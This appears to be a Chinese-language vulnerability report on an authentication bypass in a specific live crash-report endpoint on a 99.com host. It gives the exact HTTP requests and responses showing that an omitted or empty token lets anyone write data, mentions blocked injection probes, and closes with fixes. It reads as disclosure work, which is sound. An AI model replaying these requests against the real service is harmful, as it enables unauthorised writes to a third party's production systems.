# 99.com 客户端崩溃上报接口 msg.php：token 缺失/为空即跳过鉴权，匿名可任意写入

## 结论
`http://haha.99.com/enmyerrormsg/msg.php` 的鉴权实现为「只在 token 非空时才校验」：
- 不带 `token` 参数 → 跳过校验，受理写入
- `token=`（空串）→ 跳过校验，受理写入
- `token=0000`（非空且错）→ `{"code":-2,"msg":"invalid token"}`

GET 与 POST 均成立。无需账号、会话、Cookie、时间戳或任何密钥。

## 前置条件
- 能访问互联网，直连该 HTTP 端点
- 无需任何身份凭据

## 复现（按顺序，每步都有明确判据）

### 0) 基线：确认请求进入业务逻辑
```http
POST /enmyerrormsg/msg.php HTTP/1.1
Host: haha.99.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 6

type=1
```
响应：`{"code":-1,"msg":"msg参数不能为空","data":[]}`
→ 说明不是前置 403/WAF 拦截，而是业务层在判参数。

### 1) 对照：证明 token 校验确实存在
```http
GET /enmyerrormsg/msg.php?msg=PAX_G3&client=PC&token=0000 HTTP/1.1
Host: haha.99.com
```
响应：`HTTP/1.1 200` `{"code":-2,"msg":"invalid token","data":[]}`
（traffic 1794267975-2986）

### 2) 绕过 A：完全不提交 token（GET）
```http
GET /enmyerrormsg/msg.php?msg=PAX_G1 HTTP/1.1
Host: haha.99.com
```
响应：`HTTP/1.1 200` `{"code":200,"msg":"success","data":{"ip":"<出口IP>"}}`
（traffic 1794267963-2985）

### 3) 绕过 B：token 传空串（POST）
```http
POST /enmyerrormsg/msg.php HTTP/1.1
Host: haha.99.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 27

msg=PAX_P5&client=PC&token=
```
响应：`HTTP/1.1 200` `{"code":200,"msg":"success","data":{"ip":"<出口IP>"}}`
（traffic 1794267992-2994）

### 4) 绕过 C：连 client 都不需要
```http
POST /enmyerrormsg/msg.php HTTP/1.1
Host: haha.99.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 11

msg=PAX_P1
```
响应：`HTTP/1.1 200` `{"code":200,"msg":"success","data":{"ip":"<出口IP>"}}`
（traffic 1794267988-2991）
→ 证明写入无任何身份绑定（无 client/版本/设备约束）。

## 判据汇总
| 请求 | 期望回显 | 含义 |
|---|---|---|
| 无 msg | `code=-1 / msg参数不能为空` | 进入业务层 |
| 非空错误 token | `code=-2 / invalid token` | 校验存在 |
| 缺失/空 token | `code=200 / success` | 校验被跳过，写入受理 |

真假分叉明确（-2 vs 200），可直接排除「本来就没有鉴权」的误判：
若服务端本无 token 逻辑，错误 token 也不会返回 -2。

## 失败与边界（实测观察）
- `msg` 含单引号 → HTTP 502，耗时约 5.0s（后端异常，别拿来当判据）
- SLEEP/引号类注入 payload → HTTP 405 / 2657B，云 WAF 拦截 → 本面未验证出注入/存储型
- 端点只写不读：未取得读取他人数据、会话或服务器权限
- 验证时用纯字母数字标记串（PAX_G1 等），一次一条，避免污染生产数据

## 修复建议
1. token 校验默认拒绝：参数缺失、空值、长度不符一律鉴权失败，不得跳过。
2. 增加时间戳 + nonce + 服务端限流去重，并绑定合法客户端设备/版本。
3. 对 `client`/`msg`/`filename` 做长度与字符集白名单；写库参数化；展示端 HTML 转义。
4. 该端点纳入统一鉴权网关并记录审计日志。
